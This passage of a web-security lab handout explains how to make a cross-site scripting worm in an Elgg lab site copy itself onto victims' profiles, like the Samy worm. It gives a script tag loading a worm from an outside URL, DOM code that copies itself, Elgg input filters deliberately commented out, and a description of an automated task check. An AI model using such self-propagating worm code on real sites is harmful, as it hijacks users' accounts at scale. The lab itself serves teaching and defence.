To become a real worm, the malicious JavaScript program should be able to propagate itself. Namely, whenever some people view an infected profile, not only will their profiles be modified, the worm will also be propagated to their profiles, further affecting others who view these newly infected profiles. This way, the more people view the infected profiles, the faster the worm can propagate. This is exactly the same mechanism used by the Samy Worm: within just 20 hours of its October 4, 2005 release, over one million users were affected, making Samy one of the fastest spreading viruses of all time. The JavaScript code that can achieve this is called a *self-propagating cross-site scripting worm*. In this task, you need to implement such a worm, which not only modifies the victim's profile and adds the user "Samy" as a friend, but also adds a copy of the worm itself to the victim's profile, so the victim is turned into an attacker.

To achieve self-propagation, when the malicious JavaScript modifies the victim's profile, it should copy itself to the victim's profile. There are several approaches to achieve this, and we will discuss two common approaches.

**Link Approach:** If the worm is included using the `src` attribute in the `<script>` tag, writing self-propagating worms is much easier. We have discussed the `src` attribute in Task 1, and an example is given below. The worm can simply copy the following `<script>` tag to the victim's profile, essentially infecting the profile with the same worm.

```html
<script type="text/javascript" src="http://www.example.com/xss_worm.js">
</script>
```

> **Note:** There is no `www.example.com`: for a file of your own, use `/var/www/csp`, as in Task 1.

**DOM Approach:** If the entire JavaScript program (that is, the worm) is embedded in the infected profile, to propagate the worm to another profile, the worm code can use DOM APIs to retrieve a copy of itself from the web page. An example of using DOM APIs is given below. This code gets a copy of itself, and displays it in an alert window:

```html
<script id="worm">
   var headerTag = "<script id=\"worm\" type=\"text/javascript\">"; // ①
   var jsCode = document.getElementById("worm").innerHTML;          // ②
   var tailTag = "</" + "script>";                                  // ③

   var wormCode = encodeURIComponent(headerTag + jsCode + tailTag); // ④

   alert(jsCode);
</script>
```

It should be noted that `innerHTML` (line ②) only gives us the inside part of the code, not including the surrounding `script` tags. We just need to add the beginning tag `<script id="worm">` (line ①) and the ending tag `</script>` (line ③) to form an identical copy of the malicious code.

When data are sent in HTTP POST requests with the `Content-Type` set to `application/x-www-form-urlencoded`, which is the type used in our code, the data should also be encoded. The encoding scheme is called *URL encoding*, which replaces non-alphanumeric characters in the data with `%HH`, a percentage sign and two hexadecimal digits representing the ASCII code of the character. The `encodeURIComponent()` function in line ④ is used to URL-encode a string.

**Note:** In this lab, you can try both Link and DOM approaches, but the DOM approach is required, because it is more challenging and it does not rely on external JavaScript code.

### Elgg's Countermeasures

This subsection is only for information, and there is no specific task to do. It shows how Elgg defends against the XSS attack. Elgg does have built-in countermeasures, and we have disabled them to make the attack work. Actually, Elgg uses two countermeasures. One is a custom built security plugin, HTMLawed, which validates the user input and removes the tags from the input. We have commented out the invocation of the plugin inside the `filter_tags()` function in `input.php`, which is located inside `vendor/elgg/elgg/engine/lib/`. See the following:

```php
function filter_tags($var) {
   // return elgg_trigger_plugin_hook('validate', 'input', null, $var);
   return $var;
}
```

In addition to HTMLawed, Elgg also uses PHP's built-in method `htmlspecialchars()` to encode the special characters in user input, such as encoding `<` to `&lt;`, `>` to `&gt;`, etc. This method is invoked in `dropdown.php`, `text.php`, and `url.php` inside the `vendor/elgg/elgg/views/default/output/` folder. We have commented them out to turn off the countermeasure.

> **Note:** Elgg is in `/var/www/elgg`, so these files are in `/var/www/elgg/vendor/elgg/elgg/`; edit them with `sudo` if you want to try the countermeasures.

> **Check:** the Check takes two runs, as its visits can take up to a minute: the first starts them in the background and says so, and the next one, about a minute later, reports how they went.
>
> The visits first empty Alice's and Boby's profiles (every field, their display names back to SEED's, and no widgets or message board posts on their profile pages), give the site back its name from SEED's database, and remove Samy from Boby's friends. Then, in a hidden tab of your Firefox, they log in as Alice and open Samy's profile. Once her profile has changed, they again remove anything else her visit put on her profile page (widgets, message board posts, other things she made), so the only code there is in her profile fields, and they log in as Boby and open Alice's profile (not Samy's).
>
> The Check passes when Boby then has Samy as a friend, from his visit, and his profile holds a copy of hers (each field she has filled in holds just the same in his), so it would spread from him too. Do not use Elgg until the visits are over. The Check cannot tell the Link approach from the DOM approach: the DOM approach is still the one this task asks for.
